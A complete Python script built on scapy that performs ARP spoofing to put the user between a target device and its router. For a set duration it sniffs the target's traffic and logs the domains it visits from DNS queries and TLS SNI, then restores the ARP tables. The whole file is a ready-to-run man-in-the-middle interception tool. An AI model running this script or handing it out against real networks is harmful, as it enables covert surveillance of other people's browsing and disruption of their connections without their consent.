import sys
import time
import re
import threading
from scapy.all import ARP, Ether, srp, sendp, conf, sniff, IP, DNS, DNSQR, TCP, Raw

conf.verb = 0

def get_mac(ip):
    """Finds a device's real MAC address by sending an ARP request."""
    arp_request = ARP(pdst=ip)
    broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
    packet = broadcast / arp_request
    result = srp(packet, timeout=3, verbose=False)[0]
    if result:
        return result[0][1].hwsrc
    return None

def spoof(target_ip, target_mac, spoof_ip):
    """Sends a single forged, properly addressed ARP reply to target_mac,
    telling it that we are spoof_ip."""
    ether = Ether(dst=target_mac)
    arp = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    packet = ether / arp
    sendp(packet, verbose=False)

def restore(target_ip, target_mac, source_ip, source_mac):
    """Sends the correct ARP mapping back, undoing the spoof."""
    ether = Ether(dst=target_mac)
    arp = ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=source_ip, hwsrc=source_mac)
    packet = ether / arp
    sendp(packet, count=4, verbose=False)

def extract_sni(pkt):
    """Pulls a plausible domain name out of a TLS ClientHello's SNI field.
    This is a simplified heuristic parser, not a full TLS parser."""
    try:
        raw_bytes = bytes(pkt[Raw].load)
        if raw_bytes[0] != 0x16:  # TLS handshake record type
            return None
        text = raw_bytes.decode("latin-1", errors="ignore")
        match = re.search(r"[a-zA-Z0-9][a-zA-Z0-9\-\.]{3,255}\.[a-zA-Z]{2,24}", text)
        if match:
            return match.group(0)
    except Exception:
        return None
    return None

def run_spoof(target_ip, gateway_ip, duration_seconds=30):
    print(f"Resolving MAC addresses for {target_ip} and {gateway_ip}...")
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)

    if not target_mac or not gateway_mac:
        print("Could not resolve one or both MAC addresses. Aborting, nothing was spoofed.")
        return

    print(f"Target: {target_ip} ({target_mac})")
    print(f"Gateway: {gateway_ip} ({gateway_mac})")
    print(f"Starting ARP spoof for {duration_seconds} seconds. Press Ctrl+C to stop early.")

    captured_packets = []
    domains_seen = []

    def capture_handler(pkt):
        if IP not in pkt or (pkt[IP].src != target_ip and pkt[IP].dst != target_ip):
            return
        captured_packets.append(pkt)

        if DNS in pkt and pkt[DNS].qr == 0 and DNSQR in pkt:
            try:
                domain = pkt[DNSQR].qname.decode(errors="ignore").rstrip(".")
                domains_seen.append({"domain": domain, "source": "DNS query"})
            except Exception:
                pass

        elif TCP in pkt and Raw in pkt and pkt[TCP].dport == 443:
            sni = extract_sni(pkt)
            if sni:
                domains_seen.append({"domain": sni, "source": "TLS SNI"})

    def run_sniffer():
        sniff(filter=f"host {target_ip}", prn=capture_handler, store=False, timeout=duration_seconds)

    sniffer_thread = threading.Thread(target=run_sniffer)
    sniffer_thread.start()

    try:
        start_time = time.time()
        packet_count = 0
        while time.time() - start_time < duration_seconds:
            spoof(target_ip, target_mac, gateway_ip)
            spoof(gateway_ip, gateway_mac, target_ip)
            packet_count += 2
            time.sleep(2)
        print(f"Sent {packet_count} spoof packets over {duration_seconds} seconds.")
        sniffer_thread.join()
        print(f"Captured {len(captured_packets)} packet(s) involving {target_ip}")

        unique_domains = {}
        for d in domains_seen:
            unique_domains[d["domain"]] = d["source"]

        print(f"\nFound {len(unique_domains)} unique domain(s):")
        for domain, source in sorted(unique_domains.items()):
            print(f"  {domain:<40} ({source})")
    except KeyboardInterrupt:
        print("\nStopped early by user.")
    finally:
        print("Restoring real ARP tables...")
        restore(target_ip, target_mac, gateway_ip, gateway_mac)
        restore(gateway_ip, gateway_mac, target_ip, target_mac)
        print("Done. Devices should have normal connectivity again.")

if __name__ == "__main__":
    target_ip = input("Target device IP (the device you want to inspect): ").strip()
    gateway_ip = input("Gateway IP (your router, e.g. 192.168.100.1): ").strip()
    duration = input("Duration in seconds (default 30): ").strip()
    duration = int(duration) if duration.isdigit() else 30

    run_spoof(target_ip, gateway_ip, duration)